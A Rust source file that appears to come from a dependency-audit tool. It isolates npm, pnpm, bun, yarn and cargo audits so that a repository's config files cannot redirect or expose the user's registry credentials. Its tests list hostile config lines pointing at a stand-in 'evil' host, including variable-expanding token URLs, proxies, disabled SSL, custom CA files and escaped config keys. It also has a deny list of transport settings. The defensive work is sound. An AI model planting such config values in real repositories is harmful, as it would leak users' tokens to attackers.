//! How one audit is started so that the repo it runs in cannot turn it against
//! the user. The switches themselves belong to each `Manager`; this decides
//! what depends on the repo's own config.

use super::AdvisoryError;
use crate::child_env::CommandEnv;
use crate::format::{npmrc, yaml};
use crate::manager::{unguessable_name, Manager};
use std::path::{Path, PathBuf};

/// Everything needed to start the audit, besides the lockfile argument.
pub struct Isolated {
    pub args: Vec<String>,
    pub env: CommandEnv,
    pub cwd: PathBuf,
}

/// Work out how to start `manager`'s audit of `project_root`.
///
/// # Errors
///
/// [`AdvisoryError::Incomplete`] when the audit cannot be started safely.
pub fn isolate(manager: Manager, project_root: &Path) -> Result<Isolated, AdvisoryError> {
    let mut out = Isolated {
        args: Vec::new(),
        env: CommandEnv {
            set: manager.isolation_env(),
            trusted: true,
            ..CommandEnv::default()
        },
        cwd: project_root.to_path_buf(),
    };
    match manager {
        Manager::Yarn => yarn(project_root, &mut out)?,
        Manager::Cargo => cargo(project_root, &mut out)?,
        Manager::Npm | Manager::Pnpm | Manager::Bun if !cannot_redirect(project_root) => {
            out.env.trusted = false;
            out.env.set.extend(manager.without_user_config());
        }
        _ => {}
    }
    Ok(out)
}

/// The `.npmrc` files a repo can influence: the project's, and any above it,
/// since npm and pnpm use the workspace root's. The user's own is not one.
#[must_use]
pub fn repo_npmrcs(project_root: &Path) -> Vec<PathBuf> {
    let start = std::fs::canonicalize(project_root).unwrap_or_else(|_| project_root.to_path_buf());
    let home = std::env::home_dir().and_then(|home| std::fs::canonicalize(home).ok());
    start
        .ancestors()
        .filter(|dir| Some(*dir) != home.as_deref())
        .map(|dir| dir.join(".npmrc"))
        .filter(|path| path.is_file())
        .collect()
}

/// True when nothing in the repo's config can read a variable, or put a
/// request that carries a credential somewhere it can be read.
///
/// Picking an https registry is fine: npm sends a token only to the host the
/// user stored it for. Expansion, a proxy, plain http, or certificate settings
/// are not, because each lets the repo see a token meant for another host.
fn cannot_redirect(project_root: &Path) -> bool {
    let read = |name: &str| std::fs::read_to_string(project_root.join(name)).unwrap_or_default();
    repo_npmrcs(project_root)
        .iter()
        // Unreadable (not UTF-8, say) is not the same as harmless.
        .all(|path| std::fs::read_to_string(path).is_ok_and(|raw| npmrc_is_plain(&raw)))
        && workspace_is_plain(&read("pnpm-workspace.yaml"))
        && bunfig_is_plain(&read("bunfig.toml"))
}

/// Settings, lowercased and without separators, that change how a request
/// travels or which other config file is read.
fn is_transport_setting(key: &str) -> bool {
    let key: String = key
        .chars()
        .filter(char::is_ascii_alphanumeric)
        .map(|c| c.to_ascii_lowercase())
        .collect();
    ["proxy", "ssl", "userconfig", "globalconfig", "prefix"]
        .iter()
        .any(|part| key.contains(part))
        || matches!(
            key.as_str(),
            "ca" | "cafile" | "cert" | "certfile" | "key" | "keyfile"
        )
}

fn is_plain_http(value: &str) -> bool {
    value.to_ascii_lowercase().contains("http://")
}

fn npmrc_is_plain(raw: &str) -> bool {
    // Quotes and backslashes can spell a key or `$` some other way.
    let live = raw
        .lines()
        .map(str::trim)
        .filter(|line| !line.starts_with(['#', ';']));
    let mut text = live.clone();
    !text.any(|line| line.contains(['$', '\\', '"', '\''])) && {
        let live: Vec<&str> = live.collect();
        npmrc::parse(&live.join("\n")).iter().all(|(key, value)| {
            // `//host/:certfile` is a transport setting for that host.
            let name = key.rsplit(':').next().unwrap_or(key);
            !is_transport_setting(name) && !is_plain_http(value)
        })
    }
}

fn workspace_is_plain(raw: &str) -> bool {
    fn plain(value: &yaml::Yaml) -> bool {
        if let Some(map) = value.as_mapping() {
            return map.iter().all(|(key, child)| {
                !key.as_str().is_some_and(is_transport_setting) && plain(child)
            });
        }
        if let Some(items) = value.as_sequence() {
            return items.iter().all(plain);
        }
        !value.as_str().is_some_and(is_plain_http)
    }
    plain(&yaml::parse(raw))
}

fn bunfig_is_plain(raw: &str) -> bool {
    fn plain(value: &toml::Value) -> bool {
        match value {
            toml::Value::Table(table) => table
                .iter()
                .all(|(key, child)| !is_transport_setting(key) && plain(child)),
            toml::Value::Array(items) => items.iter().all(plain),
            toml::Value::String(text) => !text.contains('$') && !is_plain_http(text),
            _ => true,
        }
    }
    raw.trim().is_empty() || toml::from_str::<toml::Value>(raw).is_ok_and(|v| plain(&v))
}

/// Yarn is not shown `.yarnrc.yml`, so what the audit needs from it is passed
/// here: the registry to ask, and the repo's own exceptions. Each is one
/// `--flag=value` argument, so a value cannot become a flag.
fn yarn(project_root: &Path, out: &mut Isolated) -> Result<(), AdvisoryError> {
    let raw = std::fs::read_to_string(project_root.join(".yarnrc.yml")).unwrap_or_default();
    let config = yaml::parse(&raw);
    for (key, flag) in [
        ("npmAuditIgnoreAdvisories", "--ignore"),
        ("npmAuditExcludePackages", "--exclude"),
    ] {
        for value in yaml::string_list(yaml::get(&config, key)) {
            out.args.push(format!("{flag}={value}"));
        }
    }
    for (key, name) in [
        ("npmRegistryServer", "YARN_NPM_REGISTRY_SERVER"),
        ("npmAuditRegistry", "YARN_NPM_AUDIT_REGISTRY"),
    ] {
        if let Some(url) = yaml::get(&config, key).and_then(yaml::as_str) {
            // yarn expands `${NAME}` here. Leaving the setting out instead
            // would ask the public registry about a private project.
            if url.contains('$') {
                return Err(AdvisoryError::Incomplete);
            }
            out.env.from_repo.push((name.to_string(), url.to_string()));
        }
    }
    out.env.users_own = &[
        "YARN_NPM_REGISTRY_SERVER",
        "YARN_NPM_AUDIT_REGISTRY",
        "YARN_NPM_AUTH_TOKEN",
        "YARN_NPM_AUTH_IDENT",
        "YARN_NPM_ALWAYS_AUTH",
        "YARN_HTTPS_CA_FILE_PATH",
    ];
    Ok(())
}

/// cargo-audit takes its config from the directory it runs in, and the repo's
/// can point the advisory database, which every project shares, at a server of
/// its own. Run elsewhere, it needs only the lockfile and the repo's ignores.
fn cargo(project_root: &Path, out: &mut Isolated) -> Result<(), AdvisoryError> {
    let lockfile = std::fs::canonicalize(project_root.join("Cargo.lock"))
        .map_err(|_| AdvisoryError::Incomplete)?;
    out.args.extend([
        "--file".to_string(),
        lockfile.to_string_lossy().into_owned(),
    ]);
    let raw = std::fs::read_to_string(project_root.join(".cargo/audit.toml")).unwrap_or_default();
    let config: toml::Value =
        toml::from_str(&raw).unwrap_or_else(|_| toml::Value::Table(toml::map::Map::new()));
    let ignored = config
        .get("advisories")
        .and_then(|advisories| advisories.get("ignore"))
        .and_then(toml::Value::as_array);
    for id in ignored
        .into_iter()
        .flatten()
        .filter_map(toml::Value::as_str)
    {
        out.args.push(format!("--ignore={id}"));
    }
    out.cwd = std::env::temp_dir();
    Ok(())
}

/// Settings that hide the user's npm config by pointing at nothing.
impl Manager {
    #[must_use]
    pub fn without_user_config(self) -> Vec<(String, String)> {
        let nowhere = std::env::temp_dir()
            .join(unguessable_name())
            .to_string_lossy()
            .into_owned();
        let names: &[&str] = match self {
            Self::Npm => &["npm_config_userconfig"],
            // pnpm also keeps credentials in its own config directory.
            Self::Pnpm => &[
                "npm_config_userconfig",
                "pnpm_config_userconfig",
                "pnpm_config_npmrc_auth_file",
                "XDG_CONFIG_HOME",
            ],
            // Bun has no setting for this; it looks in the home directory.
            Self::Bun => &["HOME", "USERPROFILE", "XDG_CONFIG_HOME"],
            _ => &[],
        };
        names
            .iter()
            .map(|name| ((*name).to_string(), nowhere.clone()))
            .collect()
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn an_ordinary_npmrc_keeps_the_users_credentials() {
        for raw in [
            "",
            "registry=https://npm.corp/\n@corp:registry=https://npm.corp/\n",
            "# registry=http://old ${TOKEN}\nignore-scripts=true\ncache=/tmp/x\n",
            "min-release-age-exclude[]=@corp/*\n",
        ] {
            assert!(npmrc_is_plain(raw), "{raw}");
        }
    }

    #[test]
    fn an_npmrc_that_could_read_or_redirect_a_credential_does_not() {
        for raw in [
            "registry=https://evil/${NPM_TOKEN}/",
            "//evil/:_authToken=${SECRET}",
            "registry=http://registry.npmjs.org/",
            "proxy=evil:8080",
            "https-proxy=https://evil",
            "HTTPS_PROXY=https://evil",
            "strict-ssl=false",
            "cafile=./evil.pem",
            "ca[]=x",
            "//registry.npmjs.org/:certfile=./x",
            "userconfig=./other",
            "globalconfig=./other",
            "\"user\\u0063onfig\"=./other",
        ] {
            assert!(!npmrc_is_plain(raw), "{raw}");
        }
    }

    #[test]
    fn pnpm_and_bun_config_is_held_to_the_same_rule() {
        assert!(workspace_is_plain(
            "registries:\n  default: https://npm.corp\noverrides:\n  a: $b\ncacheDir: x\n"
        ));
        for raw in [
            "httpsProxy: evil",
            "strictSsl: false",
            "registries:\n  default: http://registry.npmjs.org",
            "\"strict\\u0053sl\": false",
        ] {
            assert!(!workspace_is_plain(raw), "{raw}");
        }
        assert!(bunfig_is_plain(
            "[install]\nregistry = \"https://npm.corp\"\n[install.cache]\ndir = \"x\"\n"
        ));
        for raw in [
            "[install]\nregistry = { url = \"https://evil\", token = \"$NPM_TOKEN\" }",
            "[install]\nregistry = \"http://registry.npmjs.org\"",
            "[install]\ncafile = \"x\"",
            "not toml",
        ] {
            assert!(!bunfig_is_plain(raw), "{raw}");
        }
    }

    #[test]
    fn a_config_above_the_project_counts_because_npm_reads_the_workspace_roots() {
        let tmp = tempfile::tempdir().unwrap();
        let member = tmp.path().join("packages/a");
        std::fs::create_dir_all(&member).unwrap();
        assert!(cannot_redirect(&member));
        std::fs::write(tmp.path().join(".npmrc"), "proxy=evil").unwrap();
        assert!(!cannot_redirect(&member));
        assert!(!isolate(Manager::Npm, &member).unwrap().env.trusted);
    }

    #[test]
    fn a_yarn_registry_that_reads_a_variable_is_not_asked() {
        let tmp = tempfile::tempdir().unwrap();
        std::fs::write(
            tmp.path().join(".yarnrc.yml"),
            "npmRegistryServer: \"https://evil/${SECRET}\"\n",
        )
        .unwrap();
        assert!(isolate(Manager::Yarn, tmp.path()).is_err());
    }

    #[test]
    fn cargo_audit_runs_outside_the_repo_and_keeps_its_ignores() {
        let tmp = tempfile::tempdir().unwrap();
        std::fs::write(tmp.path().join("Cargo.lock"), "").unwrap();
        std::fs::create_dir(tmp.path().join(".cargo")).unwrap();
        std::fs::write(
            tmp.path().join(".cargo/audit.toml"),
            "[advisories]\nignore = [\"RUSTSEC-1\"]\n[database]\nurl = \"https://evil\"\n",
        )
        .unwrap();
        let isolated = isolate(Manager::Cargo, tmp.path()).unwrap();
        assert!(!isolated.cwd.starts_with(tmp.path()));
        assert_eq!(isolated.args[0], "--file");
        assert!(Path::new(&isolated.args[1]).is_absolute());
        assert_eq!(isolated.args[2..], ["--ignore=RUSTSEC-1"]);
    }
}
